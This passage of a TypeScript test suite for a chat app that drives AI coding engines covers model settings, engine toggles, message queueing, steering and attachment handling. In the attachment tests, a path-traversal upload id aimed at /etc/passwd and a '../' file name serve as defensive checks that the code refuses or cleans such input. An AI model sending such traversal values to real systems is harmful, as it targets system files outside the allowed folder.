    expect(t.messages.at(-1)).toMatchObject({ type: 'chat.updated', chat: { id: chat.id, model, thinking } })
    expect(JSON.parse(readFileSync(chatFile(t, chat.id), 'utf8'))).toMatchObject({ model, thinking })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    expect(t.alpha[0]?.options).toMatchObject({ model, thinking })

    t.handle({ type: 'chat.setModel', chatId: chat.id, thinking })
    const updated = t.messages.at(-1)
    expect(updated?.type === 'chat.updated' && 'model' in updated.chat).toBe(false)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'again' })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    expect(t.alpha[1]?.options.model).toBe(FAKE_DEFAULTS.defaultModel)
    expect(t.alpha[1]?.options.thinking).toBe(thinking)
    expect(JSON.parse(readFileSync(chatFile(t, chat.id), 'utf8')).model).toBeUndefined()

    t.core.close()
    const reopened = chatOf(setupEngines(t.garage).core, chat.id)
    expect(reopened?.model).toBeUndefined()
    expect(reopened?.thinking).toBe(thinking)
  })

  it('rejects a model or thinking level the engine does not offer, and a change while a turn runs', async () => {
    const t = setupEngines()
    await t.core.refreshEngines()
    const chat = folderChat(t)
    expect(() => t.handle({ type: 'chat.setModel', chatId: chat.id, model: 'nope' })).toThrow(/model "nope"/)
    expect(() => t.handle({ type: 'chat.setModel', chatId: chat.id, thinking: 'nope' as never })).toThrow(
      /thinking level "nope"/,
    )
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })
    expect(() => t.handle({ type: 'chat.setModel', chatId: chat.id, model: FAKE_MODELS[0]! })).toThrow(/turn/)
    expect(chatOf(t.core, chat.id)?.model).toBeUndefined()
  })

  it("keeps the chat's own thinking level on another engine only where that model takes it", async () => {
    const alpha = createFakeAdapter([], 0)
    const betaOffers = { models: FAKE_MODELS, thinking: ['low', 'medium'] as ThinkingLevel[] }
    const detect = async () => ({ installed: true, signedIn: true, ...betaOffers })
    const beta: Adapter = { ...alpha, id: 'beta', detect }
    const t = open(tempDir(), [{ ...alpha, id: 'alpha' }, beta], 'alpha')
    await t.core.refreshEngines()
    t.handle({ type: 'chat.setModel', chatId: 'main', thinking: 'low' })
    t.handle({ type: 'chat.setModel', chatId: 'main', engine: 'beta', model: otherModel, thinking: 'low' })
    expect(chatOf(t.core, 'main')).toMatchObject({ engine: 'beta', model: otherModel, thinking: 'low' })
    expect(() => t.handle({ type: 'chat.setModel', chatId: 'main', engine: 'beta', model: otherModel, thinking: 'high' })).toThrow(
      /offers no thinking level "high"/,
    )
  })

  it('keeps a chat whose saved engine is gone, refuses to send, then follows the Chat list once it can run', async () => {
    const t = setupEngines()
    const chat = folderChat(t)
    const saved = JSON.parse(readFileSync(chatFile(t, chat.id), 'utf8'))
    writeFileSync(chatFile(t, chat.id), JSON.stringify({ ...saved, engine: 'removed' }))
    t.core.close()

    const reopened = setupEngines(t.garage)
    expect(engineOf(reopened.core, chat.id)).toBe('removed')
    expect(() => reopened.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })).toThrow(
      /Engine "removed" is not available/,
    )
    expect(entriesOf(reopened.core, chat.id)).toEqual([])
    expect(statusOf(reopened.core, chat.id)).toBe('idle')
    // Once the engines are detected, the Chat list holds the default engine's model, and the chat moves onto it.
    await reopened.core.refreshEngines()
    expect(engineOf(reopened.core, chat.id)).toBe('alpha')
    reopened.handle({ type: 'chat.send', chatId: chat.id, text: 'hi' })
    expect(reopened.alpha).toHaveLength(1)
  })

})

describe('settings', () => {
  const settingsFile = (t: { garage: string }) => join(t.garage, 'settings.json')
  const engineInfo = (core: Core, id: string) => core.engines().find((e) => e.id === id)

  it('starts with every engine off, refuses to send, and points at Settings', () => {
    const fake = recording(createFakeAdapter(textScript, 0))
    const t = open(tempDir(), [fake.adapter], 'fake', TEST_STOP_GRACE_MS, [])
    expect(t.core.engines()).toEqual([{ id: 'fake', name: 'Fake', enabled: false, installed: false, signedIn: false, completes: true }])
    expect(JSON.parse(readFileSync(settingsFile(t), 'utf8')).engines).toEqual({})
    // Named as the user knows it ("Fake"), never by its id ("fake").
    expect(() => t.handle({ type: 'chat.send', chatId: 'main', text: 'hi' })).toThrow('Fake is off. Turn it on in Settings.')
    expect(fake.calls).toHaveLength(0)
    expect(entriesOf(t.core, 'main')).toEqual([])
    expect(createChat(t).engine).toBe('fake')
    expect(() => t.handle({ type: 'chat.create', name: 'Named', engine: 'fake' })).toThrow('Fake is off. Turn it on in Settings.')
  })

  it('turns an engine on, saves it in settings.json and tells every client', async () => {
    const garage = tempDir()
    const work = join(garage, 'work')
    const t = open(garage, [createFakeAdapter(textScript, 0)], 'fake', TEST_STOP_GRACE_MS, [])
    t.handle({ type: 'engine.setEnabled', engine: 'fake', enabled: true })
    expect(t.messages.at(-1)).toEqual({
      type: 'engine.updated',
      engine: { id: 'fake', name: 'Fake', enabled: true, installed: false, signedIn: false, completes: true },
    })
    expect(JSON.parse(readFileSync(settingsFile(t), 'utf8'))).toEqual({ engines: { fake: true }, workFolder: work, movedOutVersion: 4 })
    t.handle({ type: 'chat.send', chatId: 'main', text: 'hi' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(types(entriesOf(t.core, 'main'))).toContain('text.completed')

    t.core.close()
    const reopened = open(garage, [createFakeAdapter(textScript, 0)], 'fake', TEST_STOP_GRACE_MS, [])
    expect(engineInfo(reopened.core, 'fake')?.enabled).toBe(true)
    reopened.handle({ type: 'engine.setEnabled', engine: 'fake', enabled: false })
    // Reopened, it's a garage from before Where agents edit was saved, so it moves to In the folder once.
    expect(JSON.parse(readFileSync(settingsFile(t), 'utf8'))).toEqual({
      engines: { fake: false },
      workFolder: work,
      movedOutVersion: 4,
      gitMode: 'folder',
      gitModeVersion: 1,
      gitModeNotice: { kept: 0 },
    })
  })

  it('keeps other settings when saving and rejects an unknown engine', () => {
    const garage = tempDir()
    writeFileSync(join(garage, 'settings.json'), JSON.stringify({ engines: { gone: true }, theme: 'dark' }))
    const t = open(garage, [createFakeAdapter([], 0)], 'fake', TEST_STOP_GRACE_MS, [])
    expect(() => t.handle({ type: 'engine.setEnabled', engine: 'nope', enabled: true })).toThrow(/Unknown engine/)
    t.handle({ type: 'engine.setEnabled', engine: 'fake', enabled: true })
    expect(JSON.parse(readFileSync(settingsFile(t), 'utf8'))).toEqual({
      engines: { gone: true, fake: true },
      theme: 'dark',
      // An older garage, moved to In the folder once (git-mode-migration.ts).
      gitMode: 'folder',
      gitModeVersion: 1,
      gitModeNotice: { kept: 0 },
      workFolder: join(garage, 'work'),
      // and offered the extensions that left for the Marketplace and were on by default, once (moved-out.ts); Browser,
      // back in Kothar and on by default back then, stays on.
      movedOutVersion: 4,
      movedOut: ['git', 'notes', 'artifacts', 'deep-research', 'inspector', 'bookmarks'],
      extensions: { browser: { enabled: true } },
    })
  })

  it('lets a chat pick a model only on an engine that is on', async () => {
    const alpha = createFakeAdapter([], 0)
    const t = open(tempDir(), [{ ...alpha, id: 'alpha' }, { ...alpha, id: 'beta', name: 'Beta Code' }], 'alpha', TEST_STOP_GRACE_MS, [
      'alpha',
    ])
    await t.core.refreshEngines()
    const pick = { type: 'chat.setModel', chatId: 'main', engine: 'beta', model: otherModel } as const
    expect(() => t.handle(pick)).toThrow('Beta Code is off. Turn it on in Settings.')
    t.handle({ type: 'engine.setEnabled', engine: 'beta', enabled: true })
    t.handle(pick)
    expect(chatOf(t.core, 'main')).toMatchObject({ engine: 'beta', model: otherModel })
  })

  it('gives new chats the default engine when it is on, else the first engine that is on', () => {
    const base = createFakeAdapter([], 0)
    const t = open(tempDir(), [{ ...base, id: 'alpha' }, { ...base, id: 'beta' }], 'alpha', TEST_STOP_GRACE_MS, [
      'beta',
    ])
    expect(createChat(t).engine).toBe('beta')
    t.handle({ type: 'engine.setEnabled', engine: 'alpha', enabled: true })
    expect(createChat(t).engine).toBe('alpha')
  })

  it('reports what each engine detected, and a detect that throws as not installed', async () => {
    const ok = stubAdapter(() => ({ prompt() {}, interrupt() {}, respond() {}, close() {} }))
    const broken: Adapter = { ...ok, id: 'broken', detect: () => Promise.reject(new Error('no binary')) }
    const t = open(tempDir(), [ok, broken], 'stub', TEST_STOP_GRACE_MS, [])
    await t.core.refreshEngines()
    expect(t.core.engines()).toEqual([
      { id: 'stub', enabled: false, installed: true, signedIn: true },
      { id: 'broken', enabled: false, installed: false, signedIn: false, detail: 'no binary' },
    ])
    expect(t.messages.filter((m) => m.type === 'engine.updated')).toHaveLength(2)
  })

  it('names and orders each engine\'s models, newest Claude first per provider, snapshots hidden', async () => {
    const session = () => ({ prompt() {}, interrupt() {}, respond() {}, close() {} })
    const listing = (id: string, models: string[], defaultModel: string): Adapter => ({
      ...stubAdapter(session),
      id,
      detect: async () => ({ installed: true, signedIn: true, models, defaultModel }),
    })
    const prefixed = [
      'openai/gpt-5',
      'anthropic/claude-haiku-4-5',
      'anthropic/claude-haiku-4-5-20251001',
      'anthropic/claude-opus-4-8',
      'anthropic/claude-haiku-5-5',
      'anthropic/claude-fable-5',
      'anthropic/claude-opus-5',
      'anthropic/claude-opus-5-5',
    ]
    const engines = [
      listing('pi', prefixed, 'anthropic/claude-haiku-4-5-20251001'),
      listing('claude-code', ['claude-haiku-4-5', 'claude-opus-5-5', 'claude-sonnet-5'], 'claude-opus-5-5'),
    ]
    const t = open(tempDir(), engines, 'pi', TEST_STOP_GRACE_MS, [])
    await t.core.refreshEngines()
    const [pi, claude] = t.core.engines()
    expect(pi).toMatchObject({
      models: [
        { id: 'openai/gpt-5', label: 'openai/gpt-5' },
        { id: 'anthropic/claude-fable-5', label: 'Fable 5' },
        { id: 'anthropic/claude-opus-5-5', label: 'Opus 5.5' },
        { id: 'anthropic/claude-opus-5', label: 'Opus 5' },
        { id: 'anthropic/claude-opus-4-8', label: 'Opus 4.8' },
        { id: 'anthropic/claude-haiku-5-5', label: 'Haiku 5.5' },
        { id: 'anthropic/claude-haiku-4-5', label: 'Haiku 4.5' },
      ],
      defaultModel: 'openai/gpt-5',
    })
    expect(claude).toMatchObject({
      models: [
        { id: 'claude-opus-5-5', label: 'Opus 5.5' },
        { id: 'claude-sonnet-5', label: 'Sonnet 5' },
        { id: 'claude-haiku-4-5', label: 'Haiku 4.5' },
      ],
      defaultModel: 'claude-opus-5-5',
    })
  })
})

describe('queue', () => {
  const userTexts = (core: Core, id: string) =>
    entriesOf(core, id).flatMap((e) => (e.type === 'user.message' ? [e.text] : []))
  const queueOf = (core: Core, id: string) => chatOf(core, id)?.queue.map((q) => q.text)

  it('queues messages sent during a turn, logs each, and sends them as one prompt when it ends', async () => {
    const t = setup(permissionScript)
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'one' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'two' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'three' })
    expect(userTexts(t.core, chat.id)).toEqual(['one'])
    expect(queueOf(t.core, chat.id)).toEqual(['two', 'three'])
    const last = t.messages.at(-1)
    expect(last).toMatchObject({ type: 'chat.queue', chatId: chat.id, queue: [{ text: 'two' }, { text: 'three' }] })

    await until(() => statusOf(t.core, chat.id) === 'waiting')
    const request = entriesOf(t.core, chat.id).find((e) => e.type === 'permission.requested')
    if (request?.type !== 'permission.requested') throw new Error('no request')
    t.handle({ type: 'permission.respond', chatId: chat.id, requestId: request.requestId, allow: true })
    await until(() => userTexts(t.core, chat.id).length === 3)

    expect(userTexts(t.core, chat.id)).toEqual(['one', 'two', 'three'])
    expect(t.calls[1]?.prompt?.endsWith('two\n\nthree')).toBe(true)
    expect(queueOf(t.core, chat.id)).toEqual([])
    expect(t.messages).toContainEqual({ type: 'chat.queue', chatId: chat.id, queue: [] })
    expect(statusOf(t.core, chat.id)).not.toBe('idle')
  })

  it('sends the queue after a stopped or failed turn too', async () => {
    const t = setup(permissionScript)
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'one' })
    await until(() => statusOf(t.core, chat.id) === 'waiting')
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'two' })
    t.handle({ type: 'chat.interrupt', chatId: chat.id })
    await until(() => userTexts(t.core, chat.id).length === 2)
    expect(entriesOf(t.core, chat.id).find((e) => e.type === 'turn.completed')).toMatchObject({ error: 'Interrupted' })
    expect(userTexts(t.core, chat.id)).toEqual(['one', 'two'])

    const emits: ((event: EngineEvent) => void)[] = []
    const failing = setup(
      stubAdapter((_machine, _options, emit) => {
        emits.push(emit)
        return { prompt() {}, interrupt() {}, respond() {}, close() {} }
      }),
    )
    const other = folderChat(failing)
    failing.handle({ type: 'chat.send', chatId: other.id, text: 'go' })
    failing.handle({ type: 'chat.send', chatId: other.id, text: 'next' })
    emits[0]?.({ type: 'session.ended', error: 'crashed' })
    expect(userTexts(failing.core, other.id)).toEqual(['go', 'next'])
    expect(statusOf(failing.core, other.id)).toBe('running')
  })

  it('removes a queued message by id, ignoring one that is already gone', () => {
    const t = setup(permissionScript)
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'one' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'two' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'three' })
    const [two] = chatOf(t.core, chat.id)?.queue ?? []
    if (!two) throw new Error('nothing queued')
    t.handle({ type: 'chat.unqueue', chatId: chat.id, id: two.id })
    expect(queueOf(t.core, chat.id)).toEqual(['three'])
    expect(t.messages.at(-1)).toMatchObject({ type: 'chat.queue', queue: [{ text: 'three' }] })
    const count = t.messages.length
    t.handle({ type: 'chat.unqueue', chatId: chat.id, id: two.id })
    expect(t.messages).toHaveLength(count)
  })

  it('sends nothing queued while Kothar quits', async () => {
    const t = setup(permissionScript)
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'one' })
    await until(() => statusOf(t.core, chat.id) === 'waiting')
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'two' })
    await t.core.close()
    expect(userTexts(t.core, chat.id)).toEqual(['one'])
    expect(t.calls).toHaveLength(1)
  })

  it('keeps the queue and reports why when it cannot be sent', async () => {
    const t = setup(permissionScript)
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'one' })
    await until(() => statusOf(t.core, chat.id) === 'waiting')
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'two' })
    t.handle({ type: 'engine.setEnabled', engine: 'fake', enabled: false })
    t.handle({ type: 'chat.interrupt', chatId: chat.id })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    expect(userTexts(t.core, chat.id)).toEqual(['one'])
    expect(queueOf(t.core, chat.id)).toEqual(['two'])
    expect(t.messages).toContainEqual({ type: 'error', message: expect.stringMatching(/is off/) })

    t.handle({ type: 'engine.setEnabled', engine: 'fake', enabled: true })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'three' })
    expect(userTexts(t.core, chat.id)).toEqual(['one', 'two', 'three'])
    expect(queueOf(t.core, chat.id)).toEqual([])
  })

  it('still refuses an empty message', () => {
    const t = setup(permissionScript)
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'one' })
    expect(() => t.handle({ type: 'chat.send', chatId: chat.id, text: '  ' })).toThrow(/empty/)
    expect(queueOf(t.core, chat.id)).toEqual([])
  })
})

describe('steering', () => {
  const steerer = (script: FakeStep[]) => setup(createFakeAdapter(script, 0, { steering: true }))
  const queued = (core: Core, id: string) => chatOf(core, id)?.queue ?? []
  const users = (core: Core, id: string) =>
    entriesOf(core, id).flatMap((e) => (e.type === 'user.message' ? [{ text: e.text, midTurn: e.midTurn }] : []))
  const replyOnly: FakeStep[] = [{ type: 'text.completed', text: 'Done' }]

  it('logs a steered message where the turn took it in, after the tool result, and starts no other turn', async () => {
    const t = steerer(permissionScript)
    const chat = folderChat(t)
    expect(t.core.engines()[0]).toMatchObject({ steering: true })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'one' })
    await until(() => statusOf(t.core, chat.id) === 'waiting')
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'use y instead', steer: true })
    expect(queued(t.core, chat.id)).toMatchObject([{ text: 'use y instead', steering: true }])

    const request = entriesOf(t.core, chat.id).find((e) => e.type === 'permission.requested')
    if (request?.type !== 'permission.requested') throw new Error('no request')
    t.handle({ type: 'permission.respond', chatId: chat.id, requestId: request.requestId, allow: true })
    await until(() => statusOf(t.core, chat.id) === 'idle')

    expect(types(entriesOf(t.core, chat.id)).slice(-4)).toEqual([
      'tool.completed',
      'user.message',
      'text.completed',
      'turn.completed',
    ])
    expect(users(t.core, chat.id)).toEqual([
      { text: 'one', midTurn: undefined },
      { text: 'use y instead', midTurn: true },
    ])
    expect(queued(t.core, chat.id)).toEqual([])
    expect(t.calls).toHaveLength(1)
    const log = readFileSync(join(t.garage, 'chats', chat.id, 'log.jsonl'), 'utf8')
    expect(log).toContain('"text":"use y instead","midTurn":true')
  })

  it('keeps a steer ahead of the queued messages, and sends it first after a turn that never took it in', async () => {
    const t = steerer(replyOnly)
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'one' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'later' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'nudge', steer: true })
    expect(queued(t.core, chat.id).map((q) => [q.text, q.steering])).toEqual([
      ['nudge', true],
      ['later', undefined],
    ])
    await until(() => t.calls.length === 2)
    expect(t.calls[1]?.prompt?.endsWith('nudge\n\nlater')).toBe(true)
    expect(users(t.core, chat.id)).toEqual([
      { text: 'one', midTurn: undefined },
      { text: 'nudge', midTurn: undefined },
      { text: 'later', midTurn: undefined },
    ])
  })

  it('queues without steer (Alt+Enter), and on Enter when the engine cannot steer', async () => {
    for (const t of [steerer(permissionScript), setup(permissionScript)]) {
      const chat = folderChat(t)
      t.handle({ type: 'chat.send', chatId: chat.id, text: 'one' })
      await until(() => statusOf(t.core, chat.id) === 'waiting')
      const steer = t.core.engines()[0]?.steering !== true
      t.handle({ type: 'chat.send', chatId: chat.id, text: 'two', ...(steer && { steer }) })
      expect(queued(t.core, chat.id)).toMatchObject([{ text: 'two' }])
      expect(queued(t.core, chat.id)[0]?.steering).toBeUndefined()
      const request = entriesOf(t.core, chat.id).find((e) => e.type === 'permission.requested')
      if (request?.type !== 'permission.requested') throw new Error('no request')
      t.handle({ type: 'permission.respond', chatId: chat.id, requestId: request.requestId, allow: true })
      await until(() => t.calls.length === 2)
      expect(users(t.core, chat.id).map((u) => u.midTurn)).toEqual([undefined, undefined])
    }
  })

  it('returns a pending steer to the queue on Stop, which sends it next like any queued message', async () => {
    const t = steerer(permissionScript)
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'one' })
    await until(() => statusOf(t.core, chat.id) === 'waiting')
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'nudge', steer: true })
    t.handle({ type: 'chat.interrupt', chatId: chat.id })
    await until(() => t.calls.length === 2)
    expect(users(t.core, chat.id)).toEqual([
      { text: 'one', midTurn: undefined },
      { text: 'nudge', midTurn: undefined },
    ])
  })

  it('returns pending steers when the session dies without saying', async () => {
    const emits: ((event: EngineEvent) => void)[] = []
    const steered: string[] = []
    const t = setup({
      ...stubAdapter((_machine, _options, emit) => {
        emits.push(emit)
        return { prompt() {}, interrupt() {}, respond() {}, close() {}, steer: (_id, text) => steered.push(text) }
      }),
      steering: true,
    })
    const chat = folderChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'go' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'nudge', steer: true })
    expect(steered).toEqual(['nudge'])
    emits[0]?.({ type: 'session.ended', error: 'crashed' })
    expect(users(t.core, chat.id).map((u) => u.text)).toEqual(['go', 'nudge'])
  })
})

describe('attachments', () => {
  const PNG = Buffer.from('89504e470d0a1a0a', 'hex')
  const BIG_JPEG = Buffer.alloc(6 * 1024 * 1024)
  const upload = (name: string, mimeType: string, bytes: Buffer | string) => ({
    name,
    mimeType,
    base64: Buffer.from(bytes).toString('base64'),
  })
  const attachmentsDir = (t: { garage: string }, id: string) => join(t.garage, 'chats', id, 'attachments')
  const sentAttachments = (core: Core, id: string) =>
    entriesOf(core, id).flatMap((e) => (e.type === 'user.message' ? [e.attachments ?? []] : []))

  it('saves uploads as files in the chat folder, never clobbering, and logs them without their bytes', async () => {
    const t = setup(textScript)
    const chat = folderChat(t)
    const dir = attachmentsDir(t, chat.id)
    t.handle({
      type: 'chat.send',
      chatId: chat.id,
      text: 'look',
      attachments: [
        upload('image.png', 'image/png', PNG),
        upload('image.png', 'image/png', 'second'),
        upload('../.notes.txt', 'text/plain', 'hello'),
      ],
    })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    const again = [upload('image.png', 'image/png', 'x')]
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'again', attachments: again })
    await until(() => statusOf(t.core, chat.id) === 'idle')

    expect(sentAttachments(t.core, chat.id)).toEqual([
      [
        { name: 'image.png', path: join(dir, 'image.png'), mimeType: 'image/png', size: PNG.length },
        { name: 'image.png', path: join(dir, 'image-2.png'), mimeType: 'image/png', size: 6 },
        { name: '../.notes.txt', path: join(dir, 'notes.txt'), mimeType: 'text/plain', size: 5 },
      ],
      [{ name: 'image.png', path: join(dir, 'image-3.png'), mimeType: 'image/png', size: 1 }],
    ])
    expect(readFileSync(join(dir, 'image.png'))).toEqual(PNG)
    expect(readFileSync(join(dir, 'image-2.png'), 'utf8')).toBe('second')
    expect(readFileSync(join(dir, 'notes.txt'), 'utf8')).toBe('hello')
    expect(readFileSync(join(t.garage, 'chats', chat.id, 'log.jsonl'), 'utf8')).not.toContain('"base64"')
  })

  it('sends files with no text, and refuses a message with neither', async () => {
    const t = setup(textScript)
    expect(() => t.handle({ type: 'chat.send', chatId: 'main', text: '  ' })).toThrow('Message is empty')
    expect(() => t.handle({ type: 'chat.send', chatId: 'main', text: '', attachments: [] })).toThrow(
      'Message is empty',
    )
    t.handle({ type: 'chat.send', chatId: 'main', text: '', attachments: [upload('a.txt', 'text/plain', 'a')] })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(entriesOf(t.core, 'main')[0]).toMatchObject({ type: 'user.message', text: '' })
    expect(existsSync(join(attachmentsDir(t, 'main'), 'a.txt'))).toBe(true)
  })

  it('takes files past the old size caps, inline or streamed ahead, moving a streamed file into place', async () => {
    const t = setup(textScript)
    const big = upload('big.bin', 'application/octet-stream', Buffer.alloc(LARGE_ATTACHMENT_BYTES + 1, 1))
    const streamed = await t.core.receiveUpload(Readable.from([Buffer.alloc(LARGE_ATTACHMENTS_TOTAL_BYTES + 1, 2)]))
    expect(streamed.size).toBe(LARGE_ATTACHMENTS_TOTAL_BYTES + 1)
    const staged = join(t.garage, 'uploads', streamed.id)
    expect(existsSync(staged)).toBe(true)
    t.handle({
      type: 'chat.send',
      chatId: 'main',
      text: 'hi',
      attachments: [big, { name: 'huge.bin', mimeType: '', uploadId: streamed.id, size: streamed.size }],
    })
    await until(() => statusOf(t.core, 'main') === 'idle')
    const dir = attachmentsDir(t, 'main')
    expect(sentAttachments(t.core, 'main')[0]).toEqual([
      { name: 'big.bin', path: join(dir, 'big.bin'), mimeType: 'application/octet-stream', size: LARGE_ATTACHMENT_BYTES + 1 },
      { name: 'huge.bin', path: join(dir, 'huge.bin'), mimeType: 'application/octet-stream', size: LARGE_ATTACHMENTS_TOTAL_BYTES + 1 },
    ])
    expect(statSync(join(dir, 'huge.bin')).size).toBe(LARGE_ATTACHMENTS_TOTAL_BYTES + 1)
    expect(existsSync(staged)).toBe(false)
  })

  it('refuses a streamed file that is no longer waiting, saving nothing, and drops one on request', async () => {
    const t = setup(textScript)
    const gone = { name: 'gone.bin', mimeType: 'application/octet-stream', uploadId: 'f'.repeat(32), size: 1 }
    const send = (attachments: Upload[]) => t.handle({ type: 'chat.send', chatId: 'main', text: 'hi', attachments })
    expect(() => send([upload('ok.txt', 'text/plain', 'ok'), gone])).toThrow('gone.bin is no longer waiting to be sent')
    expect(() => send([{ ...gone, uploadId: '../../etc/passwd' }])).toThrow('no longer waiting')
    expect(existsSync(attachmentsDir(t, 'main'))).toBe(false)
    const dropped = await t.core.receiveUpload(Readable.from([Buffer.from('x')]))
    t.core.dropUpload(dropped.id)
    expect(() => send([{ ...gone, uploadId: dropped.id }])).toThrow('no longer waiting')
    expect(t.calls).toEqual([])
  })

  it('refuses files past the largest attachment in Settings when sent, saving nothing; a change applies at once', async () => {
    const t = setup(textScript)
    const send = (attachments: Upload[]) => t.handle({ type: 'chat.send', chatId: 'main', text: 'hi', attachments })
    // The default, 200 MB, refuses a bigger streamed file from its length alone.
    await expect(t.core.receiveUpload(Readable.from([Buffer.from('x')]), DEFAULT_ATTACHMENT_LIMIT + 1)).rejects.toThrow(
      'bigger than the largest attachment, 200 MB',
    )
    expect(t.core.workFolder().attachmentLimit).toBeUndefined()

    // Staged under one limit, sent under a lower one: refused by name, inline or streamed, and nothing saved.
    const staged = await t.core.receiveUpload(Readable.from([Buffer.alloc(2000)]))
    t.handle({ type: 'attachmentLimit.set', bytes: 1000 })
    expect(JSON.parse(readFileSync(join(t.garage, 'settings.json'), 'utf8')).attachmentLimit).toBe(1000)
    expect(t.messages.findLast((m) => m.type === 'workFolder.updated')).toMatchObject({ workFolder: { attachmentLimit: 1000 } })
    expect(() => send([upload('ok.txt', 'text/plain', 'ok'), upload('big.bin', '', Buffer.alloc(1001))])).toThrow(
      'big.bin is 1 KB. The largest attachment is 1 KB (change it in Settings).',
    )
    expect(() => send([{ name: 'clip.mov', mimeType: 'video/mp4', uploadId: staged.id, size: 2000 }])).toThrow('clip.mov is 2 KB')
    await expect(t.core.receiveUpload(Readable.from([Buffer.alloc(600), Buffer.alloc(600)]))).rejects.toThrow('largest attachment, 1 KB')
    expect(existsSync(attachmentsDir(t, 'main'))).toBe(false)
    expect(t.calls).toEqual([])

    // No limit: the same file goes, and a big stream is taken.
    t.handle({ type: 'attachmentLimit.set', bytes: 0 })
    send([{ name: 'clip.mov', mimeType: 'video/mp4', uploadId: staged.id, size: 2000 }])
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(sentAttachments(t.core, 'main')[0]).toMatchObject([{ name: 'clip.mov', size: 2000 }])
    const huge = await t.core.receiveUpload(Readable.from([Buffer.alloc(1_000_000)]), DEFAULT_ATTACHMENT_LIMIT * 10)
    expect(huge.size).toBe(1_000_000)

    // Back to the default: settings.json leaves it out again. A bad value is refused.
    t.handle({ type: 'attachmentLimit.set', bytes: DEFAULT_ATTACHMENT_LIMIT })
    expect(JSON.parse(readFileSync(join(t.garage, 'settings.json'), 'utf8')).attachmentLimit).toBeUndefined()
    expect(() => t.handle({ type: 'attachmentLimit.set', bytes: -1 })).toThrow('whole number of bytes')
  })

  it('saves Debug mode, off unless turned on, and sends it with the settings', () => {
    const t = setup(textScript)
    expect(t.core.workFolder().debugMode).toBeUndefined()
    t.handle({ type: 'debugMode.set', on: true })
    expect(JSON.parse(readFileSync(join(t.garage, 'settings.json'), 'utf8')).debugMode).toBe(true)
    expect(t.messages.findLast((m) => m.type === 'workFolder.updated')).toMatchObject({ workFolder: { debugMode: true } })
    t.handle({ type: 'debugMode.set', on: false })
    expect(JSON.parse(readFileSync(join(t.garage, 'settings.json'), 'utf8')).debugMode).toBeUndefined()
    expect(t.core.workFolder().debugMode).toBeUndefined()
    expect(() => t.handle({ type: 'debugMode.set', on: 'yes' as unknown as boolean })).toThrow('Debug mode is on or off')
  })

  it('keeps first-run setup in settings.json, so an empty main folder is never set up', () => {
    const t = setup(textScript)
    const saved = () => JSON.parse(readFileSync(join(t.garage, 'settings.json'), 'utf8')).setup
    expect(t.core.workFolder().setup).toBeUndefined()

    // Community extensions turned on, then off again with nothing installed: forgotten.
    t.handle({ type: 'setup.note', what: 'on' })
    expect(saved()).toEqual({ extensions: 'on' })
    expect(t.messages.findLast((m) => m.type === 'workFolder.updated')).toMatchObject({ workFolder: { setup: { extensions: 'on' } } })
    t.handle({ type: 'setup.note', what: 'off' })
    expect(saved()).toBeUndefined()
    expect(t.core.workFolder().setup).toBeUndefined()

    // One installed stays, even turned off after; gone through to the end stays too.
    t.handle({ type: 'setup.note', what: 'installed' })
    t.handle({ type: 'setup.note', what: 'off' })
    t.handle({ type: 'setup.note', what: 'done' })
    expect(saved()).toEqual({ extensions: 'installed', done: true })
    expect(t.core.workFolder().setup).toEqual({ done: true, extensions: 'installed' })
    expect(() => t.handle({ type: 'setup.note', what: 'skip' as 'done' })).toThrow('Unknown setup note')
  })

  it('names a picture too big for image input by path only, still running the turn', async () => {
    const t = setup(textScript)
    const huge = await t.core.receiveUpload(Readable.from([Buffer.alloc(LARGE_ATTACHMENT_BYTES + 1)]))
    t.handle({
      type: 'chat.send',
      chatId: 'main',
      text: 'look',
      attachments: [upload('shot.png', 'image/png', PNG), { name: 'huge.png', mimeType: 'image/png', uploadId: huge.id, size: huge.size }],
    })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(t.calls[0]?.prompt).toContain(`- ${attachmentsDir(t, 'main')}/huge.png (image/png)`)
    expect(t.calls[0]?.images).toEqual([{ mimeType: 'image/png', base64: PNG.toString('base64') }])
  })

  it('lists every file by path in the prompt and sends every supported image as image input', async () => {
    const t = setup(textScript)
    t.handle({
      type: 'chat.send',
      chatId: 'main',
      text: 'what is this?',
      attachments: [
        upload('shot.png', 'image/png', PNG),
        upload('big.jpg', 'image/jpeg', BIG_JPEG),
        upload('report.pdf', 'application/pdf', '%PDF'),
        upload('icon.svg', 'image/svg+xml', '<svg/>'),
      ],
    })
    await until(() => statusOf(t.core, 'main') === 'idle')
